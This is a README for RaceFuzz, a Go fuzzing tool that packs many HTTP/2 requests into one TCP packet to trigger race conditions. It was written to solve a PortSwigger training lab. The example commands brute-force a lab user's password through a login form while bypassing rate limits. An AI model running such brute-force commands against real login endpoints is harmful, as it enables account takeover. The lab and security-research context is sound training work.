
# 🧪 RaceFuzz

RaceFuzz is an alternative to Burp Turbo Intruder. I made it to solve the port swigger lab "Bypassing rate limits via race conditions"
https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits

## 🚀 Why RaceFuzz Exists

ffuf is my preferred tool for fuzzing. But, it did not have feature for using the **single packet attack** described by [James Kettle](https://portswigger.net/research/james-kettle) in his white paper 👉 [**“Smashing the State Machine: the true potential of web race conditions”**](https://portswigger.net/research/smashing-the-state-machine)

### Single Packet Attack

Instead of sending requests one by one, you pack **20–30 HTTP/2 requests into one TCP packet**.All requests hit the server at almost exactly the same moment.That massively increases the chance of triggering tiny race windows that normally never show up.

## 🛠️ Install

```bash
git clone https://github.com/sarathrajendran552/racefuzz.git
cd racefuzz
go build -o racefuzz .
```

## Example Usage

```
./racefuzz \
  -u https://0ab6008103ab36018172c59c00e200fb.web-security-academy.net/login \
  -X POST \
  -H "Cookie: session=MaSsiO6OQlgcvl3wQPwVmvJkUOsbO5KF" \
  -d "csrf=8ZecIEEKT5QWHTfevZc4Tz1OLcJeLP28&username=carlos&password=FUZZ" \
  -n 10 -w wordlist
```

or without building

```
go run main.go \
  -u https://0ab6008103ab36018172c59c00e200fb.web-security-academy.net/login \
  -X POST \
  -H "Cookie: session=Q63x7hNrMaCFZVadmZkGeY1SNUp4jpY4" \
  -d "csrf=CteqrvyWUlWxLba24f5z1MASkOBWIXJv&username=carlos&password=FUZZ" \
  -n 30 -w pass
```
